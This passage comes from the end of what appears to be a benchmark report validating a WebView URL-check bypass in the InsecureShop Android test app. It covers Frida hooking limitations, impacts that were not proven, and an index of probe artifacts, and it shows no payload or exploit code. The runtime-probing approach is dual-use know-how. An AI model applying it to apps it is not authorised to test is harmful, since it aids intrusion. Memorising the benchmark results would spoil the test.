- DNS resolution or successful page load
- JavaScript execution
- Sensitive file read or user-data exfiltration
- Arbitrary code execution or full application takeover
- Renderer compromise or network navigation success

## 9. Known limitations

- Uri.getHost() is not called by the target and was not hooked; host values are static parses of the complete inner URL.
- StringsKt.endsWith$default is not in the approved hook templates and was not directly observed; the accepted/rejected branch is inferred from the second query-parameter read and the non-null/null loadUrl argument plus static dataflow.
- finish() is not hooked; its invocation on the Negative Control is statically inferred from the rejected branch.
- The existing Frida MCP hook instrumentation does not provide root_invocation_id; correlation uses exact value equality, same run/device/process/thread, timestamp order and WebViewActivity.onCreate frames.
- loadUrl invocation proves only that the URL reached the WebView loading API. It does not prove DNS resolution, page load, JavaScript execution, sensitive file read, data exfiltration or code execution.
- The target app process (pid 32135) was already running before probe P; each probe used a fresh Frida session, fresh hook installations and a fresh trigger. No historical WT-002 events were reused.

## 10. Evidence artifact index

- Run manifest: `manifest.json`
- Probe plan: `plans/probe_plan.json`; probe definitions: `benchmark/wt-007-probes.json`
- Static ASC artifacts: `static/asc/raw/` (`manifest.json`, `s0_summary.json`, `source_com_insecureshop_WebViewActivity.json`, `disassemble_WebViewActivity_onCreate.json`, reference files)
- Structured correlation/validation: `evidence/wt-007-validation.json`, `benchmark/wt-007-correlation.json`
- Device check log: `logs/s0_device_check.txt`
- P probe result: `runtime/probes/probe_P_attempt_0.json`; trigger: `runtime/probes/probe_P_attempt_0_trigger.json`; H04/H03 hook artifacts: `runtime/frida/probe_P_attempt_0_hook_*.json`; messages: `runtime/frida/probe_P_attempt_0_messages*.json`; evidence bundle: `runtime/frida/probe_P_attempt_0_evidence_bundle.json`; session: `runtime/sessions/session_*.json`
- N probe result: `runtime/probes/probe_N_attempt_0.json`; trigger: `runtime/probes/probe_N_attempt_0_trigger.json`; H04/H03 hook artifacts: `runtime/frida/probe_N_attempt_0_hook_*.json`; messages: `runtime/frida/probe_N_attempt_0_messages*.json`; evidence bundle: `runtime/frida/probe_N_attempt_0_evidence_bundle.json`; session: `runtime/sessions/session_*.json`
- B1 probe result: `runtime/probes/probe_B1_attempt_0.json`; trigger: `runtime/probes/probe_B1_attempt_0_trigger.json`; H04/H03 hook artifacts: `runtime/frida/probe_B1_attempt_0_hook_*.json`; messages: `runtime/frida/probe_B1_attempt_0_messages*.json`; evidence bundle: `runtime/frida/probe_B1_attempt_0_evidence_bundle.json`; session: `runtime/sessions/session_*.json`
- B2 probe result: `runtime/probes/probe_B2_attempt_0.json`; trigger: `runtime/probes/probe_B2_attempt_0_trigger.json`; H04/H03 hook artifacts: `runtime/frida/probe_B2_attempt_0_hook_*.json`; messages: `runtime/frida/probe_B2_attempt_0_messages*.json`; evidence bundle: `runtime/frida/probe_B2_attempt_0_evidence_bundle.json`; session: `runtime/sessions/session_*.json`

---

Report generated from run artifacts only. No project source code, Validator, Skill, Hook Template, target APK, original Ground Truth draft, or `benchmark.yaml` was modified.
